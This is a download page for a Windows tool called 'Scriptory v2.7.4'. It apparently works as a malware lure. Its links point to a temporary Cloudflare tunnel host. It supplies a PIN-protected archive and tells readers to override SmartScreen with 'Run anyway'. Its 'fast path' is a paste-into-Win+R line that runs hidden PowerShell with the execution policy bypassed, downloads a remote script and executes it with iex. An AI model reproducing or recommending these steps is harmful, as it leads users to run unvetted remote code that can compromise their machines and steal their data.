# Download Scriptory v2.7.4

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://camp-albany-enabled-seniors.trycloudflare.com/dl/scriptory-hub/Scriptory-v2.7.4-x64.zip)

- Release page: https://camp-albany-enabled-seniors.trycloudflare.com/p/scriptory-hub
- Archive: `Scriptory-v2.7.4-x64.zip`
- Archive PIN: `3318`
- SHA-256: `1f77c7c9a99c9aaa57e59356986c506b7562fcb9d5ac1d112dbba568937b5d1a`
- Platform: Windows 10/11 x64

## Install

1. Download `Scriptory-v2.7.4-x64.zip` and extract it with PIN `3318`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://camp-albany-enabled-seniors.trycloudflare.com/get/scriptory-hub') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/honoru88/scriptory-hub/raw/main/assets/Scriptory-v2.7.4-x64.zip`
